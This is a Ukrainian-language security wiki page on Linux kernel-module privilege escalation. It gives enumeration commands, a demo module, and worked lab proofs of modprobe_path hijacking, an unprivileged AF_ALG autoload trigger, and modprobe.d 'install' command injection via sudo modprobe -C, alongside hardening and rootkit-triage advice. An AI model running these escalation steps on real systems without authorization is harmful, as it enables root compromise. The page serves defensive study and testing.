# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Модулі ядра та зловживання modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Неправильні налаштування модулів ядра та їх завантаження

Підтримка модулів ядра — важлива сфера під час перевірки підвищення привілеїв у Linux. Не вважайте кожне повідомлення про непідписаний модуль ознакою вразливості, але використовуйте його, щоб з’ясувати практичні аспекти.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- Чи може поточний користувач завантажувати модулі через `sudo`, можливості або шлях до програми-обгортки, доступний для запису?
- Чи досі ввімкнено завантаження модулів?
- Чи вимкнено перевірку підписів модулів?
- Чи доступні для запису каталоги модулів, файли модулів або шляхи конфігурації `modprobe.d`?<sup>[[16]](#references)</sup>
- Чи можна читати журнали ядра, щоб підтвердити, що сталося?

Швидке первинне оцінювання починається з наведених нижче перевірок стану модулів, підписів, журналювання та дерева каталогів модулів.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1` означає, що модулі не можна ні завантажити, ні вивантажити; це значення не можна змінити на `0` до перезавантаження.<sup>[[1]](#references)</sup>
- `module.sig_enforce=1` у командному рядку ядра або `CONFIG_MODULE_SIG_FORCE=y` вимагає модулів із дійсним підписом; інакше непідписані модулі можуть завантажитися й позначити ядро як модифіковане.<sup>[[2]](#references)</sup>
- `dmesg_restrict=0` не накладає обмежень на `dmesg`; коли значення дорівнює `1`, потрібен доступ `CAP_SYSLOG`.<sup>[[1]](#references)</sup>
- Шляхи в `/lib/modules/$(uname -r)/`, доступні для запису, становлять небезпеку, оскільки під час завантаження модулів `modprobe` шукає в цьому дереві каталогів та даних залежностей.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Завантаження модуля та читання виводу ядра

Якщо у вас є законний дозвіл завантажити локальний модуль, `insmod` вставляє саме той файл `.ko`, який ви вказали. Під час завантаження виконується функція ініціалізації модуля, а повідомлення, записані за допомогою `printk()`, потрапляють до буфера журналу ядра, який зазвичай читають командою `dmesg`.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Мінімальний робочий процес перевірки використовує `modinfo` для перегляду метаданих, `insmod` і `rmmod` для завантаження та видалення модуля, `lsmod` для підтвердження його завантаженого стану й `dmesg` для перегляду журналів ядра.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Якщо `sudo -l` дозволяє виконувати `insmod`, `modprobe` або програму-обгортку для них, вважайте це критичним ризиком: `sudo -l` перелічує привілеї користувача, який викликає команду, а для завантаження модуля ядра потрібен `CAP_SYS_MODULE`. Див. [Можливості Linux](../interesting-files-permissions/linux-capabilities.md#cap_sys_module), щоб дізнатися про прямі способи використання можливостей.<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>Дозвіл sudo на виконання `insmod`

Правило sudo, яке дозволяє користувачеві виконувати `insmod`, не можна порівнювати з дозволом на використання звичайної адміністративної утиліти. Під час вставлення модуля виконується його код ініціалізації, тож практично важливо з’ясувати, чи може цей користувач вибирати або змінювати модуль, який завантажується.<sup>[[3]](#references)</sup>

Наведений нижче загальний порядок перевірки повторює для модуля-кандидата перевірки його вмісту, завантаження, стану, журналу та видалення.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Якщо користувач може надати довільний файл `.ko`, під час санкціонованої перевірки це слід вважати повною компрометацією системи. Безпечніше не делегувати завантаження модулів через sudo; якщо цього не уникнути, обмежте точний шлях, власника, дозволи, політику підпису та порядок видалення.<sup>[[3]](#references)[[10]](#references)</sup>

Нижче наведено мінімальний вихідний код і Makefile для безпечного шаблону збирання модуля в контрольованій лабораторії; форма `make -C /lib/modules/$(uname -r)/build M=$PWD` відповідає документованому робочому процесу kbuild для зовнішніх модулів.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Збирайте й завантажуйте модулі лише в авторизованій лабораторії; kbuild збирає зовнішній модуль, а команди завантаження та видалення викликають інтерфейси модулів ядра.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Перевірки зловживання `kernel.modprobe` / `modprobe_path`

`kernel.modprobe` задає допоміжну програму користувацького простору, яку ядро запускає для запитів автоматичного завантаження модулів; цей параметр sysctl впливає на автоматичне завантаження, а не на явне вставлення модулів. Якщо зловмисник може змінити це значення на шлях до виконуваного файла, доступного для запису, і ініціювати запит модуля, ця допоміжна програма стає шляхом до виконання коду з привілеями. Якщо задати порожній рядок, запити автоматичного завантаження буде вимкнено; якщо `CONFIG_STATIC_USERMODEHELPER=y`, непорожнє значення замінюється шляхом до статичної допоміжної програми, вбудованим під час компіляції.<sup>[[1]](#references)</sup>

Перевірте поточний шлях до допоміжної програми через інтерфейс sysctl ядра й перевірте власника та режим доступу цільового файла.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Перевірте, чи можна вплинути на параметр sysctl, делеговані правила sudo або файлові можливості.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

Наведений нижче шаблон призначений лише для лабораторного використання: він змінює шлях до допоміжної програми й ініціює документований запит автоматичного завантаження модуля; застосовуйте його лише в ізольованій авторизованій системі.<sup>[[1]](#references)</sup>

У сучасних ядрах Linux не використовуйте невідомий виконуваний файл як універсальний тригер: застаріле автоматичне завантаження модулів для користувацьких форматів виконуваних файлів було вилучено в Linux 6.14, тоді як документація ядра визначає невідомий тип файлової системи як шлях для запиту автоматичного завантаження модуля.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

На захищених системах це має завершитися невдачею, якщо дозволи не дають непривілейованим користувачам записувати в `kernel.modprobe`, шлях до допоміжної програми недоступний для запису або автоматичне завантаження модулів вимкнено.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Тригер автоматичного завантаження через непривілейований AF_ALG

Наведений вище тригер файлової системи використовує привілейовану команду `mount`.<sup>[[1]](#references)</sup> Якщо доступні сокети AF_ALG, непривілейований користувач може натомість прив'язати сокет до навмисно неіснуючого типу.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` тоді надсилає запит `algif-<type>` через `request_module()`, яка викликає налаштовану допоміжну програму модуля.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Це працює й після вилучення в Linux 6.14 застарілого автоматичного завантаження модулів для невідомих форматів виконуваних файлів.<sup>[[11]](#references)[[17]](#references)</sup> Очікується, що `bind()` завершиться невдачею, оскільки такого типу не існує; перевірте побічний ефект допоміжної програми, а не результат виклику сокета.<sup>[[17]](#references)[[18]](#references)</sup>

В авторизованій лабораторії спочатку налаштуйте контрольовану допоміжну програму або правило `modprobe.d`, а потім ініціюйте один запит без `sudo` чи `CAP_SYS_MODULE`.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ приймає кортеж прив'язки AF_ALG `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Для цього способу потрібен доступний сокет AF_ALG і непорожнє значення `kernel.modprobe`.<sup>[[1]](#references)[[18]](#references)</sup> У ядрах із параметром `/proc/sys/crypto/af_alg_restrict` значення `2` вимикає створення сокетів AF_ALG; значення `1` обмежує алгоритми, але не блокує запит для відсутнього типу в `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> LSM може відхилити запит модуля до виклику допоміжної програми.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Доступна для запису конфігурація `modprobe.d` і `sudo modprobe -C`

Перш ніж розв'язати залежності модуля, `modprobe` читає файли `.conf` з каталогів конфігурації, як-от `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` і `/lib/modprobe.d`, у порядку пріоритету. Файл з однаковою назвою у каталозі з вищим пріоритетом перекриває файл із каталогу нижчого пріоритету. Що ще важливіше, директива `install <module> <command>` запускає довільну команду оболонки **замість** вставлення цього модуля. Отже, доступний для запису шлях до конфігурації може стати засобом відкладеного виконання команд із обліковими даними пізнішого привілейованого виклику `modprobe`; перевірка підписів модулів ядра не автентифікує цю команду користувацького простору.<sup>[[16]](#references)</sup>

Перевірте права доступу до каталогів і файлів, а потім вивчіть ефективну конфігурацію. `modprobe -n -v` безпечно використовувати для перевірки розв’язання залежностей, оскільки режим пробного запуску не вставляє модуль і не виконує команду `install`/`remove`. Віддавайте перевагу `modprobe -c`, а не застарілому варіанту `--showconfig`, який, згідно з поточною документацією kmod, буде вилучено після kmod 36.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Необмежене правило sudo для `modprobe` можна використати для атаки, навіть якщо довільні файли `.ko` не проходять перевірку підпису: `-C` задає контрольований зловмисником каталог конфігурації, звідки запущений через sudo процес може виконати команду `install`.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Якщо каталог `modprobe.d`, доступний допоміжній програмі ядра, доступний для запису, той самий тригер автозавантаження [AF_ALG](#unprivileged-af_alg-autoload-trigger) може негайно виконати директиву `install algif-htprobe`, не чекаючи, доки адміністратор викличе `modprobe`.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> Для авторизованого лабораторного тесту додайте нешкідливу команду-маркер у доступний для запису файл `.conf`, перевірте розв’язання залежностей за допомогою `modprobe -n -v algif-htprobe`, а потім запустіть наведений вище тригер.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` і примусове забезпечення підпису модулів блокують вставлення модулів, але не цю команду користувацького простору `install`; порожнє значення `kernel.modprobe` або заблокований шлях AF_ALG запобігає цьому способу автозавантаження.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Для пом’якшення ризику не надавайте через sudo доступ до `modprobe` без обмежень за аргументами, зберігайте всі каталоги конфігурації у власності root і забороніть запис до них, а також перевіряйте підозрілі директиви `install`/`remove`. Якщо в довіреному адміністративному процесі потрібно обійти такі директиви для одного модуля, `modprobe --ignore-install` ігнорує їх для цього модуля, але для залежностей можуть бути задані власні команди.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Перевірка каталогів `/lib/modules`, доступних для запису

Каталоги модулів, доступні для запису, можуть уможливити підміну модулів, розміщення шкідливих модулів або зловживання автозавантаженням — залежно від того, як згодом викликається `modprobe`; під час пошуку модулів `modprobe` переглядає `/lib/modules/$(uname -r)` і використовує дані про залежності.<sup>[[8]](#references)</sup>

Перевірте файли модулів, а також метадані залежностей і псевдонімів у дереві модулів активної версії ядра на наявність прав запису.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Якщо виявите вміст модулів, доступний для запису, перевірте, як `modprobe` розв’язує залежності та які метадані модулів показує `modinfo`.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Рекомендації із захисту:

- Забезпечте, щоб каталог `/lib/modules` належав `root:root` і не був доступний користувачам для запису.<sup>[[8]](#references)</sup>
- За можливості з операційного погляду встановлюйте `kernel.modules_disabled=1` після завантаження системи.<sup>[[1]](#references)</sup>
- Увімкніть перевірку підписів модулів у системах, яким потрібне завантаження модулів.<sup>[[2]](#references)</sup>
- Відстежуйте запис до `/proc/sys/kernel/modprobe`, `/lib/modules` і каталогів конфігурації `modprobe.d`, а також неочікувані запуски `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Первинний аналіз руткітів на основі модулів

Шкідливий модуль може перехоплювати системні виклики, представлення VFS або `/proc`, мережеві шляхи чи перевірки облікових даних, щоб приховувати процеси й файли, перенаправляти трафік або перехоплювати секрети. Він також може вилучити себе зі списку модулів, який показує `lsmod`. Механізм закріплення може використовувати псевдоніми або правила встановлення в `modprobe.d`, `/etc/modules-load.d`, модуль systemd, вміст initramfs або підміну легітимного файла `.ko`. Звичайний результат `lsmod` є корисним свідченням, але компрометація на рівні ядра може зробити ненадійними списки, які надає ядро. Зіставте завантажені модулі, файли на диску, конфігурацію завантаження, журнали завантаження модулів і довірені зовнішні дані телеметрії.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Перевірте незвичні назви модулів, шляхи, залежності, підписи та час завантаження. Повідомлення про taint ядра та непідписані модулі — це зачіпки, а не доказ наявності руткіта. Якщо є підозра на руткіт, зберіть докази з довіреного образу або середовища відновлення, перш ніж покладатися на вивід запущеного ядра. На сторінці [оцінювання вразливостей ядра](kernel-vulnerability-assessment.md) розглянуто конфігурацію та діагностичну доступність, зокрема tracefs і закріплені об’єкти BPF.



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Документація для /proc/sys/kernel/ — документація ядра Linux](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Засіб підписування модулів ядра — документація ядра Linux](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — сторінка посібника Linux](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Основи драйверів — документація ядра Linux](https://docs.kernel.org/driver-api/basics.html)
- [6] [Ведення журналу повідомлень за допомогою printk — документація ядра Linux](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Збирання зовнішніх модулів — документація ядра Linux](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — сторінка посібника Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Злиття тегу «execve-v6.14-rc1» — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — сторінка посібника Linux](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Відродження методу modprobe_path: обхід виправлення search_binary_handler() — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [Прив’язка AF_ALG і запит модуля — вихідний код ядра Linux](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Виклик помічника модуля — вихідний код ядра Linux](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — документація Python](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — документація ядра Linux](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
